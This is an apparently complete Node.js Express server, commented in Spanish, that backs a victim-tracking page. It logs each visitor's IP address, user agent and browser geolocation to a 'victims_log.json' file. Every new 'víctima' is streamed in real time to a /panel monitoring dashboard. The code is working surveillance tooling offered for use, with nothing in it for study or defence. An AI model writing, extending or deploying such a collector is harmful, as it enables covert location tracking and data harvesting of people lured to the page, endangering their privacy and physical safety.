const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = 3000;

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));


let victims = [];

const logPath = path.join(__dirname, 'victims_log.json');
if (fs.existsSync(logPath)) {
  try {
    victims = JSON.parse(fs.readFileSync(logPath));
  } catch (e) {}
}


let sseClients = [];

app.get('/events', (req, res) => {
  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache',
    'Connection': 'keep-alive'
  });
  res.write('\n');
  sseClients.push(res);
  req.on('close', () => {
    sseClients = sseClients.filter(client => client !== res);
  });
});


function broadcastVictim(victim) {
  const data = JSON.stringify(victim);
  sseClients.forEach(client => client.write(`data: ${data}\n\n`));
}


app.post('/log', (req, res) => {
  const { geolocation, userAgent, timestamp, error } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

  const logEntry = {
    timestamp: timestamp || new Date().toISOString(),
    ip,
    userAgent,
    geolocation: geolocation || { error: error || 'No permitido' }
  };

  victims.push(logEntry);
  fs.writeFileSync(logPath, JSON.stringify(victims, null, 2));

  // Notificar al panel en tiempo real
  broadcastVictim(logEntry);

  console.log(' Nueva víctima:', JSON.stringify(logEntry, null, 2));
  res.json({ status: 'ok' });
});


app.get('/panel', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'panel.html'));
});

app.listen(PORT, () => {
  console.log(` Servidor activo en http://localhost:${PORT}`);
  console.log(` Panel de monitoreo: http://localhost:${PORT}/panel`);
});